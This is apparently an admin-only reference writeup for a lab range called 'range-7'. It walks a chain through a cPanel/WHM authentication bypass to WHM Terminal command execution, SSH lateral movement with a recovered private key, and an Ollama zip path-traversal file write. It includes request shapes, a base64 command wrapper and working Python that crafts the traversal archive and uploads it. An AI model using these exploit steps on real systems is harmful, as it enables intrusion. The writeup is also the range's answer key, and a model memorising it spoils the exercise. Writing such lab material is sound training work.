# range-7 — 管理员 Writeup / 参考题解（仅管理端可见）



> 赛题 ID：`range-7` · 来源文件：`writeup.md`

> 安全策略：本文件仅限管理端审计与出题校准使用，严格隔离，永不下发至选手侧 Portal。



---

<!-- source: writeup.md -->

# Range-7 Attack Chain Writeup

## 0. Scope

This writeup describes the intended Range-7 attack path in English, based on `scripts/poc_attack.sh` and the current Docker Compose topology. It is written as an attacker-side guide for the lab. It includes the important commands, payload shapes, pivot logic, and verification steps, but it does not duplicate the full PoC implementation.

The attacker is outside the Compose environment. Internal services should be reached through compromised hosts or pivots, not through Docker management commands.

## 1. Topology Summary

Range-7 has four Docker networks:

| Network | Purpose |
|---|---|
| `public_network` | Initial attacker-facing segment |
| `dmz_network` | DMZ services and the cPanel entry area |
| `internal2_network` | First internal segment and SSH lateral-movement layer |
| `internal3_network` | Deep internal segment containing the final Ollama target |

Main pivot hosts:

- `cpanel`: `public_network` `.30`, `dmz_network` `.30`, and `internal2_network` `.30`
- `linux-ssh-target`: `internal2_network` `.70` and `internal3_network` `.70`

Main attack path:

```text
External Attacker
  -> cpanel
  -> linux-ssh-target
  -> ollama
```

The high-level goal is to exploit the public cPanel/WHM surface, use the cPanel host to discover SSH lateral-movement material, pivot through `linux-ssh-target` into `internal3_network`, and exploit Ollama to place the final marker.

## 2. Target Map

| Service | Position | Vulnerability |
|---|---|---|
| `cpanel` | public `.30`, dmz `.30`, internal2 `.30` | cPanel/WHM 11.136.0.4 CVE-2026-41940 authentication bypass to WHM Terminal command execution |
| `linux-ssh-target` | internal2 `.70`, internal3 `.70` | SSH lateral movement using the private key exposed on the compromised cPanel host |
| `ollama` | internal3 `.130` | Ollama 0.1.37 CVE-2024-7773 zip path traversal / arbitrary file write through model creation |

Non-vulnerable or distraction services include `nginx-static-dmz`, `vsftpd-dmz`, `postfix-dmz`, `dnsmasq-dmz`, the internal database/cache/message services, and the `.170+` decoy containers.

## 3. Environment and Entry Position

The PoC expects a range environment file that defines the Compose project and the four dynamic subnet prefixes:

```text
COMPOSE_PROJECT_NAME=
RANGE_PUBLIC_SUBNET=
RANGE_DMZ_SUBNET=
RANGE_INTERNAL2_SUBNET=
RANGE_INTERNAL3_SUBNET=
```

The attacker-side harness in `scripts/poc_attack.sh` runs a temporary container on:

```text
${COMPOSE_PROJECT_NAME}_public_network
```

From that position, the important public target is:

```text
https://${RANGE_PUBLIC_SUBNET}.30:2087/
```

This is the cPanel/WHM management service on `cpanel`.

## 4. Initial Compromise: cPanel/WHM Authentication Bypass

The public entry point is `cpanel`. It runs cPanel/WHM 11.136.0.4 and is exercised in the lab as CVE-2026-41940, an authentication bypass that allows access to a WHM session and then to WHM Terminal command execution.

The PoC flow is:

1. Send a login request to obtain a `whostmgrsession` cookie.
2. Send a second request with a crafted `Authorization: Basic ...` header and the session cookie.
3. Extract the leaked `/cpsess##########` token from the redirect location.
4. Verify the token with an authenticated WHM API request such as:

```text
GET /cpsess##########/json-api/version
```

5. Open the WHM Terminal WebSocket:

```text
GET /cpsess##########/websocket/Shell?rows=24&cols=120
```

The PoC wraps commands in base64 before sending them through the WebSocket terminal. The command execution helper is conceptually:

```bash
COMMAND_B64="$(printf '%s' "$COMMAND" | base64 -w0)"
printf %s "$COMMAND_B64" | base64 -d | bash
```

For the first stage, run a command that proves execution and writes the user marker:

```bash
id
touch /tmp/range7_user_shell_marker
test -f /tmp/range7_user_shell_marker
```

This creates the first verifier marker on `cpanel`.

## 5. cPanel Root-Stage Command Execution

The same WHM Terminal channel is used by the PoC to create the root marker on the cPanel host:

```bash
id
touch /root/range7_root_shell_marker
test -f /root/range7_root_shell_marker
```

The challenge design also documents a CopyFail-style local privilege-escalation stage for cPanel. The current PoC drives the cPanel root-stage marker through the WHM Terminal path, then uses root-only files on the host to continue the chain.

The important post-exploitation artifacts on `cpanel` are:

```text
/root/.ssh/id_ed25519
/root/.ssh/id_ed25519.pub
/root/.bash_history
```

The shell history points to the next host:

```bash
ssh -i /root/.ssh/id_ed25519 devops@linux-ssh.internal
scp -i /root/.ssh/id_ed25519 backup.tar.gz devops@linux-ssh.internal:/tmp/
```

## 6. Pivot to linux-ssh-target

Use the SSH private key recovered from `cpanel` to access `linux-ssh-target` as `devops`:

```bash
ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/tmp/range7_known_hosts \
  -i /root/.ssh/id_ed25519 \
  devops@linux-ssh.internal
```

This command is run from the compromised `cpanel` host, not directly from the original attacker position.

`linux-ssh-target` is multi-homed:

- `${RANGE_INTERNAL2_SUBNET}.70`
- `${RANGE_INTERNAL3_SUBNET}.70`

The `devops` account is the intended landing user. After logging in, create the user marker on this host:

```bash
id
touch /tmp/range7_user_shell_marker
test -f /tmp/range7_user_shell_marker
```

The host also contains the deep-network clue:

```text
/home/devops/notes/internal3.md
```

The note identifies the final target:

```text
ollama service moved to http://ollama.internal:11434
Only linux-ssh-target segment can reach it.
Model management API is exposed for local automation.
```

## 7. Internal3 Reachability Check

The PoC explicitly checks that `cpanel` cannot directly resolve the final target alias:

```python
import socket

try:
    socket.getaddrinfo("ollama.internal", 11434)
except Exception:
    print("NO_OLLAMA_RESOLUTION")
else:
    raise SystemExit("UNEXPECTED_OLLAMA_RESOLUTION")
```

This reinforces the intended topology: `cpanel` reaches `internal2_network`, but it should not directly reach `internal3_network`.

From `linux-ssh-target`, Ollama should be reachable:

```bash
curl -fsS http://ollama.internal:11434/
```

## 8. Ollama CVE-2024-7773 Path Traversal

`ollama` is reachable only from `internal3_network`:

```text
http://ollama.internal:11434/
```

It runs Ollama 0.1.37. The intended issue is CVE-2024-7773, exercised as a zip path traversal / arbitrary file write through model creation.

The PoC builds a zip archive containing a traversal entry that points at the root marker path:

```python
import io
import zipfile

marker_path = "/root/range7_root_shell_marker"
zip_buffer = io.BytesIO()

with zipfile.ZipFile(zip_buffer, "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr(
        "../../../../../../../../.." + marker_path,
        "range-7 ollama marker\n",
    )
```

It then computes the blob digest and uploads the archive to Ollama:

```python
import hashlib
import urllib.request

payload = zip_buffer.getvalue()
digest = "sha256:" + hashlib.sha256(payload).hexdigest()

blob_req = urllib.request.Request(
    "http://ollama.internal:11434/api/blobs/" + digest,
    data=payload,
    method="POST",
    headers={"Content-Type": "application/octet-stream"},
)
urllib.request.urlopen(blob_req, timeout=20)
```

Finally, model creation references the uploaded blob:

```python
import json
import urllib.request

create_body = json.dumps({
    "model": "range7-cve-2024-7773",
    "modelfile": "FROM @" + digest,
    "stream": False,
}).encode()

create_req = urllib.request.Request(
    "http://ollama.internal:11434/api/create",
    data=create_body,
    method="POST",
    headers={"Content-Type": "application/json"},
)
urllib.request.urlopen(create_req, timeout=30)
```

When the traversal is processed, the payload writes:

```text
/root/range7_root_shell_marker
```

inside the `ollama` container.

## 9. Verification

Range-7 uses marker files instead of flags.

Expected markers:

| Stage | Service | Marker |
|---|---|---|
| cPanel user-stage command execution | `cpanel` | `/tmp/range7_user_shell_marker` |
| cPanel root-stage command execution | `cpanel` | `/root/range7_root_shell_marker` |
| SSH lateral movement as `devops` | `linux-ssh-target` | `/tmp/range7_user_shell_marker` |
| Ollama arbitrary file write | `ollama` | `/root/range7_root_shell_marker` |

Check progress from the host:

```bash
scripts/verify.sh --progress
```

Print the marker contract:

```bash
scripts/verify.sh --instructions
```

The PoC completion message recommends strict range verification from the repository root:

```bash
scripts/verify-ranges --strict range-7
```

## 10. Attack Chain Review

The chain is dependency-driven:

- `public_network` exposes the cPanel/WHM entry point.
- CVE-2026-41940 provides cPanel/WHM command execution.
- The cPanel root-stage context exposes an SSH private key and shell-history clue.
- The leaked key is valid for `devops@linux-ssh.internal`.
- `linux-ssh-target` is the only intended bridge into `internal3_network`.
- `ollama.internal:11434` is reachable from `linux-ssh-target`, not directly from cPanel or the original attacker position.
- CVE-2024-7773 writes the final root marker inside the Ollama container.

The core lesson is that a public management-plane compromise, local credential exposure, and strict network segmentation can still combine into a complete post-exploitation path when one host is allowed to bridge internal trust zones.
